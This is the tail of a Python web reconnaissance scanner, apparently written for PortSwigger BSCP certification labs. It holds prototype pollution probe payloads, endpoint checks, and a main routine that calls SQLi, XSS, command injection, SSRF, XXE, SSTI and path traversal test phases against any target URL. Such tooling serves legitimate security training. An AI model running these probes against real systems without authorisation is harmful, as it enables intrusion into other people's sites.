        except Exception:
            pass

    print("\n  Testing prototype pollution...")
    pp_payloads = [
        "/?__proto__[foo]=bar",
        "/?constructor[prototype][foo]=bar",
        "/?__proto__.foo=bar",
    ]
    for payload in pp_payloads:
        try:
            res = recon.get(payload)
            if res and "foo" in res.text:
                recon.add_finding("MEDIUM", "PROTOTYPE_POLLUTION", f"Prototype pollution via: {payload}")
        except Exception:
            pass

    print("\n  Checking WebSocket endpoints...")
    for ws_path in ["/ws", "/websocket", "/chat", "/socket", "/live"]:
        try:
            res = recon.get(ws_path)
            if res and res.status_code in (101, 200, 403):
                prefix = "wss" if recon.target.startswith("https") else "ws"
                ws_url = f"{prefix}://{recon.target[8:]}{ws_path}"
                print(f"    Possible WebSocket: {ws_url}")
                recon.add_finding("INFO", "WEBSOCKET", f"Possible WebSocket endpoint: {ws_path}")
        except Exception:
            pass

    print("\n  Testing OAuth endpoints...")
    for oauth_ep in ["/oauth/callback", "/oauth/authorize", "/oauth/token", "/authenticate"]:
        res = recon.get(oauth_ep)
        if res and res.status_code in (200, 302, 401, 403):
            location = res.headers.get("Location", "")
            print(f"    {oauth_ep}: {res.status_code} {('→ ' + location) if location else ''}")
            if location and ("redirect_uri" in location or "client_id" in location):
                recon.add_finding("MEDIUM", "OAUTH", f"OAuth endpoint found: {oauth_ep}")

    print("\n  Checking for file upload...")
    upload_res = recon.get("")
    if upload_res:
        upload_forms = re.findall(r'<input[^>]*type=["\']file["\'][^>]*name=["\']([^"\']+)["\']', upload_res.text)
        if upload_forms:
            for field_name in upload_forms:
                print(f"    Upload field: {field_name}")
                recon.add_finding("INFO", "FILE_UPLOAD", f"File upload field: {field_name}")

    print("\n  Testing business logic...")
    for ep in ["/cart", "/basket", "/checkout"]:
        res = recon.get(ep)
        if res and res.status_code == 200:
            print(f"    Cart endpoint found: {ep}")
            recon.add_finding("INFO", "BUSINESS_LOGIC", f"Cart endpoint: {ep}")


# ── REPORT ─────────────────────────────────────────────────────

def generate_report(recon):
    section("RECON REPORT SUMMARY")
    severity_order = {"CRITICAL": 0, "HIGH": 1, "MEDIUM": 2, "LOW": 3, "INFO": 4}
    sorted_findings = sorted(recon.findings, key=lambda x: severity_order.get(x["severity"], 5))
    counts = {"CRITICAL": 0, "HIGH": 0, "MEDIUM": 0, "LOW": 0, "INFO": 0}
    for f in sorted_findings:
        counts[f["severity"]] = counts.get(f["severity"], 0) + 1

    print(f"\n  Findings by severity:")
    for sev in ["CRITICAL", "HIGH", "MEDIUM", "LOW", "INFO"]:
        if counts.get(sev, 0) > 0:
            col = {"CRITICAL": Color.RED, "HIGH": Color.RED,
                   "MEDIUM": Color.YELLOW, "LOW": Color.BLUE,
                   "INFO": Color.GREEN}.get(sev)
            print(f"    {c(col, sev)}: {counts[sev]}")

    print(f"\n  Detailed findings:")
    for f in sorted_findings:
        col = {"CRITICAL": Color.RED, "HIGH": Color.RED,
               "MEDIUM": Color.YELLOW, "LOW": Color.BLUE,
               "INFO": Color.GREEN}.get(f["severity"])
        print(f"    [{c(col, f['severity'])}] {f['category']}: {f['detail']}")

    print(f"\n  Tech Stack:")
    for k, v in recon.tech_stack.items():
        print(f"    {k}: {c(Color.YELLOW, v)}")

    print(f"\n  Endpoints: {c(Color.BOLD, str(len(recon.endpoints)))}")
    print(f"  Parameters: {c(Color.BOLD, str(len(recon.params)))}")
    print(f"  Forms: {c(Color.BOLD, str(len(recon.forms)))}")
    print(f"  JS Files: {c(Color.BOLD, str(len(recon.js_urls)))}")

    print(f"\n{c(Color.BOLD, 'Recommended Next Steps:')}")
    priority = OrderedDict()
    for f in sorted_findings:
        if f["severity"] in ("CRITICAL", "HIGH") and f["category"] not in priority:
            priority[f["category"]] = f["detail"]
    if priority:
        for i, (cat, detail) in enumerate(priority.items(), 1):
            print(f"    {i}. Investigate {c(Color.YELLOW, cat)}: {detail}")
    else:
        print("    1. Manual testing with Burp Pro Active Scanner")
        print("    2. Use Param Miner on discovered endpoints")
    if recon.params:
        print(f"\n  Params to fuzz: {', '.join(sorted(recon.params))}")


# ── MAIN ───────────────────────────────────────────────────────

BSCP_STAGE_MAP = {
    1: ["headers", "js", "login", "session", "smuggling", "reflection", "xss",
        "auth", "access_control", "oauth", "jwt"],
    2: ["headers", "js", "login", "session", "smuggling", "reflection", "sqli",
        "xss", "cmdi", "ssrf", "auth", "access_control", "oauth", "jwt"],
    3: ["sqli", "xxe", "ssrf", "cmdi", "ssti", "path_traversal", "advanced"],
}


def main():
    print(BANNER)

    parser = argparse.ArgumentParser(
        description="Web Recon: Initial Enumeration Tool",
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    parser.add_argument("target", help="Target URL (e.g. https://target.example.com)")
    parser.add_argument("--cred", type=str, default=None,
                        help="Default credentials as user:pass (default: wiener:peter)")
    parser.add_argument("--cookies", type=str, default=None,
                        help="Cookies to set e.g. 'session=abc123; token=xyz'")
    parser.add_argument("--crawl", type=int, default=1,
                        help="Crawl depth (default: 1)")
    parser.add_argument("--stage", type=int, nargs="*", default=[1, 2, 3],
                        help="BSCP stages to run (default: all)")

    args = parser.parse_args()
    if args.cred:
        if ":" not in args.cred:
            print(c(Color.RED, "  [FATAL] --cred must be in user:pass format"))
            sys.exit(1)
        set_default_creds(args.cred)

    target = args.target
    if target.endswith("/"):
        target = target[:-1]
    if not target.startswith("http"):
        target = f"https://{target}"

    recon = ReconSession(target)
    if args.cookies:
        for pair in args.cookies.split(";"):
            pair = pair.strip()
            if "=" in pair:
                k, v = pair.split("=", 1)
                recon.session.cookies.set(k.strip(), v.strip())
        print(f"  Cookies: {c(Color.BOLD, args.cookies)}")

    stages = set(args.stage)
    stage_labels = {1: "XSS/CSRF/CORS/Smuggling/Auth", 2: "SQLi/SSRF/Cmdi", 3: "XXE/SSTI/PathTraversal"}

    print(f"  Target: {c(Color.BOLD, target)}")
    print(f"  Creds:  {c(Color.BOLD, DEFAULT_CREDS)}")
    print(f"  Stages: {c(Color.BOLD, ', '.join(str(s) for s in sorted(stages)))}")
    print(f"  Time:   {time.strftime('%Y-%m-%d %H:%M:%S')}\n")

    try:
        baseline_res = phase0_check_connection(recon)
        phase_crawl_discover(recon, baseline_res, args.crawl)
        phaseF1_discover_paths(recon)
        phase1_2_identify_tech(recon, baseline_res)
        phase1_1_analyze_headers(recon, baseline_res)
        phase1_3_analyze_js(recon, baseline_res)

        if any(s in stages for s in (1, 2)):
            phase1_4_default_login(recon)
            phase1_5_analyze_session(recon)
            phase1_6_smuggle_detect(recon)
            phase_recon_crawled(recon)

        reflected_params = []
        if any(s in stages for s in (1, 2)):
            reflected_params = phase2_1_test_input_reflection(recon) or []

        if 2 in stages:
            phase2_2_test_sqli(recon)
            phase2_3_test_xss(recon, reflected_params or None)
            phase2_4_test_command_injection(recon)
            phase2_5_test_ssrf(recon)

        if 3 in stages:
            phase2_6_test_xxe(recon)
            phase2_7_test_ssti(recon)
            phase2_8_test_path_traversal(recon)

        if any(s in stages for s in (1, 2)):
            phase3_test_auth(recon)
            phase3_test_access_control(recon)

        if 3 in stages:
            phase4_advanced(recon)

        generate_report(recon)

    except KeyboardInterrupt:
        print(f"\n\n{c(Color.YELLOW, '[!] Interrupted by user (Ctrl+C)')}")
        if recon.findings:
            print(f"{c(Color.DIM, 'Partial findings:')}")
            generate_report(recon)
        sys.exit(130)


if __name__ == "__main__":
    main()
